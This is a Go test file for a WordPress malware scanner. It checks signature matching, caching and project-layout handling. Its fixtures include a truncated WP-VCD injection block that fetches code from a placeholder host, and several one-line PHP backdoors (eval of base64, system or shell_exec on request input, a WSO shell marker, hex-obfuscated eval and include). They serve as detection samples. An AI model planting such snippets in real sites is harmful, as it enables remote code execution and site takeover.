package checks

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/encodia/wpatrol/internal/discovery"
	"github.com/encodia/wpatrol/internal/findings"
)

// wpvcd is the start of the block WP-VCD injects into functions.php
// (server names replaced).
const wpvcd = `<?php
if (isset($_REQUEST['action']) && isset($_REQUEST['password']) && ($_REQUEST['password'] == 'ab12cd34ef56'))
	{
$div_code_name="wp_vcd";
		switch ($_REQUEST['action'])
			{
				case 'change_domain';
					if (isset($_REQUEST['newdomain'])) { /* ... */ }
				break;
			}
	}
if ( ! function_exists( 'theme_temp_setup' ) ) {
$path=$_SERVER['HTTP_HOST'].$_SERVER[REQUEST_URI];
if($tmpcontent = @file_get_contents("http://www.example.invalid/code.php?i=".$path))
{
function theme_temp_setup($phpCode) { /* writes wp-tmp.php */ }
}
}
?><?php
// Original theme code.
add_action( 'after_setup_theme', 'mytheme_setup' );
`

func TestSignatures(t *testing.T) {
	cases := []struct {
		name, content string
		want          bool
	}{
		{"WP-VCD block", wpvcd, true},
		{"eval of base64", "<?php @eval(base64_decode('ZWNobyAxOw=='));", true},
		{"eval with mixed case", "<?php EvAl( GzInFlAtE( base64_decode($x) ) );", true},
		{"assert of request", "<?php @assert($_POST['c']);", true},
		{"system of request", "<?php system(stripslashes($_GET['cmd']));", true},
		{"command from a header", "<?php echo shell_exec($_SERVER['HTTP_X_CMD']);", true},
		{"WSO shell", "<?php $default_action = 'FilesMan'; $default_use_ajax = true;", true},
		{"hex hidden eval", `<?php $f = "\x65\x76\x61\x6c"; $f($_POST[1]);`, true},
		{"hex hidden base64", `<?php $d = "\x62\x61\x73\x65\x36\x34\x5f\x64\x65\x63\x6f\x64\x65";`, true},
		{"escaped include", `<?php @include "\057home\057site\057wp-content\057uploads\057.cache.ico";`, true},
		{"escaped include hex", `<?php @include_once("\x2fvar\x2fwww\x2f.x");`, true},

		// Legitimate code seen in popular plugins.
		{"base64 without eval", "<?php $data = json_decode( base64_decode( $token ), true );", false},
		{"eval of a fixed string", "<?php eval('$a = 1;');", false},
		{"exec of a fixed command", "<?php exec( 'convert ' . escapeshellarg( $file ) . ' out.png' );", false},
		{"request read", "<?php $id = absint( $_GET['id'] ); $sys = system_status();", false},
		{"files manager word", "<?php class FilesManager { public $mode = 'FilesManager'; }", false},
		{"binary escapes", `<?php $bom = "\xEF\xBB\xBF"; $z = "\x00\x01\x02";`, false},
		{"plain include", `<?php @include __DIR__ . '/config.php'; require_once "\n";`, false},
	}
	for _, c := range cases {
		got := matchSignature([]byte(c.content)) != ""
		if got != c.want {
			t.Errorf("%s: matched = %v, want %v (%s)", c.name, got, c.want, matchSignature([]byte(c.content)))
		}
	}
}

func TestContentMalwareScan(t *testing.T) {
	content := t.TempDir()
	clean := filepath.Join(content, "plugins", "shop", "shop.php")
	write(t, clean, "<?php\n/* Plugin Name: Shop */\nadd_action('init', 'shop_init');\n")
	write(t, filepath.Join(content, "themes", "mytheme", "functions.php"), wpvcd)
	write(t, filepath.Join(content, "themes", "twentyfifteen", "functions.php"), wpvcd)
	write(t, filepath.Join(content, "mu-plugins", "loader.php"), "<?php @eval(base64_decode('...'));")
	write(t, filepath.Join(content, "plugins", "shop", "assets", "x.js"), "eval(base64_decode('...'))") // not PHP
	// Security plugins and uploads are not scanned by this check.
	write(t, filepath.Join(content, "plugins", "wordfence", "lib", "sigs.php"), "<?php // detects 'FilesMan' and theme_temp_setup")
	write(t, filepath.Join(content, "uploads", "x.php"), "<?php @eval(base64_decode('...'));")
	write(t, filepath.Join(content, "cache", "page.php"), "<?php @eval(base64_decode('...'));")
	for _, d := range []string{"themes", "themes/mytheme", "plugins"} {
		write(t, filepath.Join(content, filepath.FromSlash(d), ".htaccess"), lockHtaccess)
	}

	env := NewEnv()
	env.StateDir = t.TempDir()
	site := discovery.Site{WebRoot: "/srv/site", ContentDir: content}
	check := NewContentMalware(env)
	fs, err := check.Run(context.Background(), site)
	identified(t, fs)
	if err != nil {
		t.Fatal(err)
	}
	check.Close()

	want := map[string]string{
		filepath.Join(content, "themes", "mytheme", "functions.php"):       "WP-VCD",
		filepath.Join(content, "themes", "twentyfifteen", "functions.php"): "WP-VCD",
		filepath.Join(content, "mu-plugins", "loader.php"):                 "eval",
		filepath.Join(content, "plugins", ".htaccess"):                     "3 .htaccess files",
	}
	if len(fs) != len(want) {
		t.Fatalf("expected %d findings, got:\n%s", len(want), messages(fs))
	}
	for _, f := range fs {
		w, ok := want[f.Path]
		if !ok || f.Severity != findings.Critical || !strings.Contains(f.Message, w) {
			t.Errorf("unexpected finding: %s %s (%s)", f.Severity, f.Path, f.Message)
		}
	}

	// Second run: nothing is read again, same result.
	reads := 0
	readForScan = func(p string, size int64) ([]byte, error) { reads++; return readHeadTail(p, size) }
	defer func() { readForScan = readHeadTail }()
	check = NewContentMalware(env)
	fs2, _ := check.Run(context.Background(), site)
	identified(t, fs2)
	if reads != 0 || len(fs2) != len(fs) {
		t.Errorf("cached run: %d reads, %d findings (want 0 reads, %d findings)", reads, len(fs2), len(fs))
	}

	// A backdoor appended to a cached clean file is found: the file changed.
	time.Sleep(10 * time.Millisecond)
	f, _ := os.OpenFile(clean, os.O_APPEND|os.O_WRONLY, 0)
	f.WriteString("\n@eval($_POST['x']);\n")
	f.Close()
	fs3, _ := check.Run(context.Background(), site)
	identified(t, fs3)
	check.Close()
	if reads != 1 || len(fs3) != len(fs)+1 {
		t.Errorf("after the change: %d reads, findings:\n%s", reads, messages(fs3))
	}
}

func TestLargeFileHeadAndTail(t *testing.T) {
	content := t.TempDir()
	big := strings.Repeat("<?php // filler line of a large library file\n", (maxWholeFile/45)+1000)
	write(t, filepath.Join(content, "plugins", "lib", "big.php"), big+"@eval(base64_decode('x'));\n")
	write(t, filepath.Join(content, "plugins", "lib", "big2.php"), "<?php @eval(base64_decode('x'));\n"+big)
	check := NewContentMalware(nil)
	fs, err := check.Run(context.Background(), discovery.Site{WebRoot: "/srv/site", ContentDir: content})
	identified(t, fs)
	if err != nil {
		t.Fatal(err)
	}
	if len(fs) != 2 {
		t.Errorf("code at the end and at the start of large files must be found:\n%s", messages(fs))
	}
}

func TestComposerProjects(t *testing.T) {
	env, _ := fakeAPI(t)

	// Bedrock: project root, web root "web", core "web/wp", content "web/app".
	proj := t.TempDir()
	web := filepath.Join(proj, "web")
	core := filepath.Join(web, "wp")
	installRelease(t, core)
	write(t, filepath.Join(web, "index.php"), "<?php require __DIR__ . '/wp/wp-blog-header.php';")
	write(t, filepath.Join(web, "wp-config.php"), "<?php require dirname(__DIR__) . '/vendor/autoload.php';")
	write(t, filepath.Join(web, "shell.php"), "<?php // dropped in the web root")
	write(t, filepath.Join(web, "app", "plugins", "shop", "shop.php"), "<?php // clean")
	write(t, filepath.Join(proj, "config", "application.php"), "<?php\n@eval(base64_decode('...'));\nConfig::define('WP_ENV', 'production');")
	write(t, filepath.Join(proj, "vendor", "acme", "lib", "x.php"), "<?php $default_action = 'FilesMan';")
	bedrock := discovery.Site{ProjectRoot: proj, WebRoot: web, CoreDir: core, ContentDir: filepath.Join(web, "app"), Layout: discovery.LayoutBedrock, Version: "6.8.3"}

	fs, err := NewCoreIntegrity(env).Run(context.Background(), bedrock)
	identified(t, fs)
	if err != nil {
		t.Fatal(err)
	}
	if len(fs) != 1 || fs[0].Path != filepath.Join(web, "shell.php") || fs[0].Severity != findings.High {
		t.Errorf("web root: expected one high finding for shell.php:\n%s", messages(fs))
	}
	fs, err = NewContentMalware(nil).Run(context.Background(), bedrock)
	identified(t, fs)
	if err != nil {
		t.Fatal(err)
	}
	if len(fs) != 2 {
		t.Errorf("bedrock project: expected config/ and vendor/ findings:\n%s", messages(fs))
	}

	// Radicle: theme code in app/ and resources/, caches in storage/.
	proj = t.TempDir()
	pub := filepath.Join(proj, "public")
	write(t, filepath.Join(pub, "content", "themes", "radicle", "index.php"), "<?php // Silence")
	write(t, filepath.Join(proj, "app", "Providers", "ThemeServiceProvider.php"), wpvcd)
	write(t, filepath.Join(proj, "resources", "views", "index.blade.php"), "@extends('layouts.app')")
	write(t, filepath.Join(proj, "storage", "framework", "views", "abc.php"), "<?php @eval(base64_decode('cached'));")
	radicle := discovery.Site{ProjectRoot: proj, WebRoot: pub, CoreDir: filepath.Join(pub, "wp"), ContentDir: filepath.Join(pub, "content"), Layout: discovery.LayoutRadicle}
	fs, err = NewContentMalware(nil).Run(context.Background(), radicle)
	identified(t, fs)
	if err != nil {
		t.Fatal(err)
	}
	if len(fs) != 1 || !strings.HasSuffix(fs[0].Path, "ThemeServiceProvider.php") || !strings.Contains(fs[0].Message, "WP-VCD") {
		t.Errorf("radicle project: expected only the provider:\n%s", messages(fs))
	}

	// Classic layout: nothing outside wp-content.
	classic := discovery.Site{ProjectRoot: core, WebRoot: core, CoreDir: core, ContentDir: filepath.Join(core, "wp-content")}
	if roots := scanRoots(classic); len(roots) != 1 {
		t.Errorf("classic: roots = %v", roots)
	}
}
